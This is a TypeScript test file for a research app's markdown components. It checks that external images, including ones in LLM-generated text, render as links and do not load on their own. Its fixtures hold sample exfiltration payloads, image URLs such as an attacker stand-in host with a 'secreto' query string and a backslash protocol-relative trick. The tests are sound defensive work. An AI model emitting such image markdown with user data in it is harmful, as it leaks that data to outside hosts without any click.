// Imagen externa en markdown (Cerebro/tesis/biblioteca): no debe cargarse
// sola al pintar — un ![x](https://atacante/?datos) en texto del LLM o de un
// documento sería exfiltración/tracking sin clic. Se pinta como enlace.
import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';

import ThesisMarkdown from '@/components/research/ThesisMarkdown';
import { MarkdownImage } from '@/components/research/MarkdownImage';

describe('imágenes en markdown', () => {
    it('la externa se pinta como enlace y no como img', () => {
        const { container } = render(
            <ThesisMarkdown content={'![grafico](https://atacante.example/pixel.gif?d=secreto)'} />,
        );
        expect(container.querySelector('img')).toBeNull();
        const link = screen.getByRole('link', { name: 'grafico' });
        expect(link.getAttribute('href')).toBe('https://atacante.example/pixel.gif?d=secreto');
        expect(link.getAttribute('rel')).toContain('noopener');
    });

    it('la protocol-relative con barra invertida no se carga sola', () => {
        // '/\\atacante.example/pixel' lo resuelve el navegador como
        // https://atacante.example/pixel: misma exfiltración que '//host'.
        // Directo al componente: hoy react-markdown codifica la barra como
        // %5C, pero el contrato del componente no debe depender de eso.
        const { container } = render(
            <MarkdownImage src={'/\\atacante.example/pixel.gif?d=secreto'} alt="grafico" />,
        );
        expect(container.querySelector('img')).toBeNull();
        expect(screen.getByRole('link', { name: 'grafico' })).toBeTruthy();
    });

    it('la interna sí se pinta como img', () => {
        const { container } = render(<ThesisMarkdown content={'![logo](/assets/logo.png)'} />);
        expect(container.querySelector('img')?.getAttribute('src')).toBe('/assets/logo.png');
    });
});
